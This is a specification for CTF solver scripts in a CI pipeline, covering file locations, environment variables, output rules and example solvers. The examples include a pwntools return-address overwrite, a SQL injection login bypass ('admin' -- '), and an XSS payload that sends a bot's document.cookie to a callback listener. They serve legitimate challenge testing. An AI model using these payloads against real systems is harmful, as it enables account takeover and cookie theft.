# Solver script specification

A solver is a script that solves the challenge with no human help and prints
the flag. When a challenge has one, CI runs it against a fresh deployment of
the challenge (or, for a challenge without an instance, against its files)
and checks that it prints one of the flags in `challenge.yml`. This proves the
challenge is solvable as deployed, and that the flag in `challenge.yml`
matches the one the challenge actually serves.

A solver is optional unless the repository sets `require_solver` in
`.challenge-ci.yml`. It is strongly recommended for every instanced
challenge.

## 1. Where it lives

CI looks for, in this order:

1. the path in the `healthcheck:` field of `challenge.yml` (the ctfcli field
   meant for this; the path is relative to `challenge.yml`);
2. `solution/solve.py`, `solution/solve.sh` or `solution/solve` (also under
   `solutions/` or `writeup/`).

```
my-challenge/
├── challenge.yml
├── Dockerfile
└── solution/
    ├── README.md
    ├── solve.py            ← the solver
    ├── requirements.txt    ← optional: extra Python packages
    └── Dockerfile          ← optional: a custom solver environment
```

How it is started:

| File | Command |
|---|---|
| `*.py` | `python3 <file>` |
| `*.sh` | `bash <file>` |
| anything else | executed directly (must be executable, with a `#!` line) |

The working directory is the solver's own directory, so relative paths such as
`open("../public/chall.bin")` work. The whole challenge directory is mounted
at `/challenge` (also given as `$CHALLENGE_DIR`). It is a throw-away copy, so
the solver may write files.

## 2. Inputs

The solver receives the target in environment variables and, for instanced
challenges, as two positional arguments: `solve.py HOST PORT` (the first
endpoint). This is the convention most existing solvers already follow
(`host = sys.argv[1]`, `port = int(sys.argv[2])`). Challenges without an
instance get no arguments. Any other argument the script reads must have a
default.

| Variable | Example | Notes |
|---|---|---|
| `CHALLENGE_HOST` | `ci.test` | Host of the first endpoint |
| `CHALLENGE_PORT` | `45100` | Port of the first endpoint |
| `CHALLENGE_URL` | `http://polypwn-web-notes-ci-team-1-1a2b3c4d.ci.test/` | URL of the first endpoint (`tcp://host:port` for TCP) |
| `CONNECTION_INFO` | `tcp://ci.test:45100` | What players see, one line per endpoint (websites with `http://`, see below) |
| `CHALLENGE_ENDPOINTS` | `[{"service": "web", "host": "web", "port": 8000, "protocol": "tcp", "type": "http", "scheme": "http", "url": "http://web:8000", "connection_info": "http://web:8000"}]` | Every endpoint, as JSON |
| `SOLVER_HOST` | `solver` | Host name the challenge can use to reach the solver (see below) |
| `CHALLENGE_DIR` | `/challenge` | The challenge directory (handouts, sources) |
| `CHALLENGE_NAME`, `CHALLENGE_CATEGORY` | `NSSHA 1`, `crypto` | From `challenge.yml` |
| `CI` | `true` | |

The `CHALLENGE_HOST`, `CHALLENGE_PORT`, `CHALLENGE_URL`, `CONNECTION_INFO`,
`CHALLENGE_ENDPOINTS` and `SOLVER_HOST` variables are only set for instanced
(`type: zync`) challenges. They come from the connection information Galvanize
gives players: TCP services on a published port of the instancer host
(`ci.test` in CI), websites on their own subdomain through Traefik. During the
event websites use `https://`; CI's Traefik serves them over plain `http://`,
which is what these variables contain. Endpoints come from `published_ports` (tcp playbook), `http_port`
(http playbook) or `expose` (custom_compose), in that order.

**Never hard-code `localhost`, an IP address or a port.** Read the variables,
with a default for local runs:

```python
import os
HOST = os.environ.get("CHALLENGE_HOST", "localhost")
PORT = int(os.environ.get("CHALLENGE_PORT", 1337))
URL = os.environ.get("CHALLENGE_URL", "http://localhost:8000")
```

## 3. Output and result

* Print the flag on **standard output**. It can appear anywhere in the output
  (`print(flag)` or `print(f"flag: {flag}")`). Only stdout is searched;
  stderr is shown in the logs but never searched.
* Print the **complete flag, exactly as players submit it**. When the challenge
  asks players to find a value and wrap it (`polycyber{<value found>}`), the
  solver wraps it too: `print(f"polycyber{{{value}}}")`, not `print(value)`.
  A solver that prints only the value fails, and CI says so explicitly.
* Exit with code **0** on success. Any other exit code fails the check, even
  if a flag was printed.
* The check passes when the exit code is 0 **and** stdout contains one of the
  flags of `challenge.yml`. Flags match the way CTFd matches them (static
  flags exactly, or ignoring case with `data: case_insensitive`; regex flags
  must match a whole line or a `prefix{...}` token).
* The solver must finish within `timeouts.solve` seconds (default 300). Close
  connections and exit: no `io.interactive()` in pwntools, no infinite loops.

When the check fails, CI says why: the exit code and the last output lines, or
how the printed flag differs from the nearest expected one (length, case,
differing positions). The real flag is never printed in the logs.

## 4. Environment

By default the solver runs in `ghcr.io/polycyber/challenge-ci-solver:1`
(linux/amd64 and arm64), based on `python:3.12-slim-trixie` with:

* Python: pwntools, requests, beautifulsoup4, pycryptodome, websocket-client,
  z3-solver, sympy (pinned versions in
  [`challenge_ci/solver/requirements.txt`](../challenge_ci/solver/requirements.txt));
* tools: `nc` (netcat-openbsd), `curl`, `socat`, `jq`, `git`, `file`, binutils.

You need something else?

* **Python packages:** add a `requirements.txt` next to the solver. CI installs
  it before running the solver.
* **Anything else:** add a `Dockerfile` next to the solver. CI builds it with the
  solver's directory as its context, then runs the solver inside it with the
  same mounts, variables and command as above. The image therefore needs
  `python3` for a `.py` solver and `bash` for a `.sh` one.

The solver connects exactly as given in the variables, like a player: to the
instancer host's published ports and, for websites, through Traefik. It also
joins the challenge's own Docker networks under the name `solver`
(`$SOLVER_HOST`), so the challenge can call it back. It has internet access, but
a solver should not need it.

### Callbacks (XSS bots, SSRF, reverse shells)

Instead of a public webhook (beeceptor, requestbin, ngrok), the solver opens its
own listener and gives the challenge `http://$SOLVER_HOST:<port>/...` as the
callback address. The challenge's containers can reach the solver under that
name; see the callback example below.

## 5. Examples

**TCP service (pwntools):**

```python
#!/usr/bin/env python3
import os
from pwn import ELF, context, flat, remote

context.log_level = "error"          # keep the output readable
elf = ELF(os.path.join(os.environ.get("CHALLENGE_DIR", ".."), "public", "chall"))
io = remote(os.environ.get("CHALLENGE_HOST", "localhost"), int(os.environ.get("CHALLENGE_PORT", 1337)))
io.sendlineafter(b"> ", flat({40: elf.symbols["win"]}))
print(io.recvall(timeout=5).decode(errors="replace"))
io.close()
```

**Website:**

```python
#!/usr/bin/env python3
import os, re, requests

url = os.environ.get("CHALLENGE_URL", "http://localhost:8000").rstrip("/")
s = requests.Session()
s.post(f"{url}/login", data={"username": "admin' -- ", "password": "x"}, timeout=10)
print(re.search(r"polycyber\{[^}]+\}", s.get(f"{url}/admin", timeout=10).text).group(0))
```

**Callback (XSS bot):**

```python
#!/usr/bin/env python3
import os, queue, threading, requests
from http.server import BaseHTTPRequestHandler, HTTPServer

got = queue.Queue()

class Hook(BaseHTTPRequestHandler):
    def do_GET(self):
        got.put(self.path)
        self.send_response(200); self.end_headers()
    def log_message(self, *args):
        pass

threading.Thread(target=HTTPServer(("0.0.0.0", 9000), Hook).serve_forever, daemon=True).start()

url = os.environ.get("CHALLENGE_URL", "http://localhost:5000")
hook = f"http://{os.environ.get('SOLVER_HOST', 'host.docker.internal')}:9000/?c="
requests.post(f"{url}/report", data={"url": f"{url}/?xss=<script>location='{hook}'+document.cookie</script>"}, timeout=10)
print(got.get(timeout=60))       # the bot's cookie, which holds the flag
```

**Offline challenge (crypto, forensics, reverse):**

```python
#!/usr/bin/env python3
import os
from pathlib import Path

data = (Path(os.environ.get("CHALLENGE_DIR", "..")) / "files" / "cipher.txt").read_text()
print(decrypt(data))
```

**Shell:**

```sh
#!/bin/sh
set -eu
curl -fsS "$CHALLENGE_URL/flag"
```

## 6. Running it yourself

```sh
challenge-ci test path/to/my-challenge          # build, deploy, check ports, solve
challenge-ci test path/to/my-challenge --keep   # leave it running to poke at it
```

This is exactly what CI runs. See ["Check your challenge before pushing"](../README.md#check-your-challenge-before-pushing)
for installing it (Python or Docker only).

## 7. Migrating an existing script

1. Rename it to `solution/solve.py` (or point `healthcheck:` at it).
2. Replace the hard-coded target with the variables above, keeping your old
   value as the default.
3. Make it print the flag and exit 0, without waiting for input.
4. List extra imports in `solution/requirements.txt`.
